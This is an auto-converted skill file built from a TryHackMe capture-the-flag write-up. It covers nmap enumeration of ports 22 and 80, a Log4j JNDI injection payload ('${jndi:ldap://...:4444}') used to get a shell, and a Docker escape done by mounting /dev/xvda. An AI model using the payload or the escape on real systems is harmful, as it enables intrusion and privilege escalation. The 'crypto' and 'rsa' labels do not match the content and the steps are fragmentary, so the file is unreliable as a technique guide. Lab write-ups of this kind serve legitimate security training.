---
id: challenge-enumeration-01be2c
name: Enumeration
description: we will use this as payload so we have here a log4j vulnerabilty let's try get shell
category: crypto
triggers: [enumeration, rsa, unknown]
tools: [nmap, docker]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: psechopath-tryhackme-writeup-9e96692822da
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Enumeration

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `psechopath-tryhackme-writeup-9e96692822da.json` (`TECH-47C7679923783ADE`)
**Source validation:** `imported`

## When to use

- Enumeration
- rsa
- Unknown

## Steps

### 1. Nmap

We see that we have 2 open ports 80, 22

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 6a:a1:2d:13:6c:8f:3a:2d:e3:ed:84:f4:c7:bf:20:32 (RSA) | 256 1d:ac:5b:d6:7c:0c:7b:5b:d4:fe:e8:fc:a1:6a:df:7a (ECDSA) |_ 256 13:ee:51:78:41:7e:3f:54:3b:9a:24:9b:06:e2:d5:14 (ED25519) 80/tcp open nagios-nsca Nagios NSCA |_http-title: Site doesn't have a title (text/plain;charset=UTF-8). No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/

### 2. Log4j Detection

we will use this as payload so we have here a log4j vulnerabilty let's try get shell Documented artifact: ${jndi:ldap://{target_ip}:4444}

### 3. Docker escape and privilege.

Let's try find the real flag and voila got real root flag Documented artifact: we will mount dev/xvda in tmp Fun flag

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
